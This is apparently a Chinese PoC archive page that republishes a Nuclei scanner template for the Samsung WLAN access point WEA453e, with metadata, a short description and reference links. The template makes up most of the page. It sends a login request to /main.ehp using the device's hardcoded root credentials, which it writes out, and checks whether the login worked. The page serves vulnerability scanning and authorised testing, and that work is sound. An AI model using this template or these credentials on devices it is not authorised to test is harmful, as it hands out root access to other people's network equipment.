---
title: 'samsung-wlan-default-login: Samsung Wlan AP (WEA453e) Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Samsung Wlan
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/samsung/samsung-wlan-default-login.yaml
biupoc_url: https://poc.biu.life/ti/9kEsvCwOa0kzsT19rhGlL32_-SHsfzHI3VzcDU0lNqtxZdSRyDT5MsOHCSI0g7u0qu2KsasCLJvGdfLkUmHLzqfwJOAlGl_Na62m1W29Hw
references:
- https://www.samsung.com/us/business/support/owners/product/400-series-wea453/
- http://www.ntsdirectclients.com/Documentation/Customersonly/SamsungWLANDOCS/Product%20Bulletins/samsungprodbulletin_wlan_010_wea453eap_launch.pdf
- https://forums.overclockers.co.uk/threads/samsung-wea302i-default-login.18920257/
- https://fccid.io/A3LWEA453E/User-Manual/Users-Manual-2529436
- https://omriinbar.medium.com/samsung-wlan-ap-wea453e-vulnerabilities-7aa4a57d4dba
- https://gbhackers.com/samsung-wlan-ap-flaws/
- https://www.manualslib.com/manual/1422622/Samsung-Wea453e.html
- https://www.scribd.com/document/435798622/WE-Standalone-AP-User-Manual
- http://www.ntsdirectclients.com/Documentation/Customersonly/SamsungWLANDOCS/Technical%20Training/wlan_day1_jan.2015_v2.4.19r.pdf
- https://fccid.io/A3LWEA453E/User-Manual/APC-Operation-Manual-Professional-Installation-Guide-1-of-2-2529410
---

# samsung-wlan-default-login: Samsung Wlan AP (WEA453e) Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9kEsvCwOa0kzsT19rhGlL32_-SHsfzHI3VzcDU0lNqtxZdSRyDT5MsOHCSI0g7u0qu2KsasCLJvGdfLkUmHLzqfwJOAlGl_Na62m1W29Hw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Samsung Wlan
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Samsung Wlan AP (WEA453e) default root credentials were discovered.

## PoC

```yaml
id: samsung-wlan-default-login

info:
  name: Samsung Wlan AP (WEA453e) Default Login
  author: pikpikcu
  severity: high
  description: Samsung Wlan AP (WEA453e) default root credentials were discovered.
  reference:
    - https://securityforeveryone.com/tools/samsung-wlan-ap-wea453e-default-credentials-scanner
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: samsung,default-login,vuln

http:
  - raw:
      - |
        POST /main.ehp HTTP/1.1
        Host: {{Hostname}}

        httpd;General;lang=en&login_id={{username}}&login_pw={{password}}

    payloads:
      username:
        - root
      password:
        - sweap12~
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "document.formParent2.changepasswd1.value"
          - "passwd_change.ehp"

      - type: status
        status:
          - 200
# digest: 490a0046304402200af63f33627a572b625bf2befcb90aaa1c3c1cd3a03cf3f65239a3b9d67325970220276ae4b550c38a56d213f7556bc8a7130b114d340c5920fb9f9a2b7bcc7ed7c4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_samsung-wlan-default-login-samsung-wlan-ap-wea453e-default-login.yaml`](../../pocs/2025/2025_samsung-wlan-default-login-samsung-wlan-ap-wea453e-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/samsung/samsung-wlan-default-login.yaml
- https://www.samsung.com/us/business/support/owners/product/400-series-wea453/
- http://www.ntsdirectclients.com/Documentation/Customersonly/SamsungWLANDOCS/Product%20Bulletins/samsungprodbulletin_wlan_010_wea453eap_launch.pdf
- https://forums.overclockers.co.uk/threads/samsung-wea302i-default-login.18920257/
- https://fccid.io/A3LWEA453E/User-Manual/Users-Manual-2529436
- https://omriinbar.medium.com/samsung-wlan-ap-wea453e-vulnerabilities-7aa4a57d4dba
- https://gbhackers.com/samsung-wlan-ap-flaws/
- https://www.manualslib.com/manual/1422622/Samsung-Wea453e.html
- https://www.scribd.com/document/435798622/WE-Standalone-AP-User-Manual
- http://www.ntsdirectclients.com/Documentation/Customersonly/SamsungWLANDOCS/Technical%20Training/wlan_day1_jan.2015_v2.4.19r.pdf
- https://fccid.io/A3LWEA453E/User-Manual/APC-Operation-Manual-Professional-Installation-Guide-1-of-2-2529410
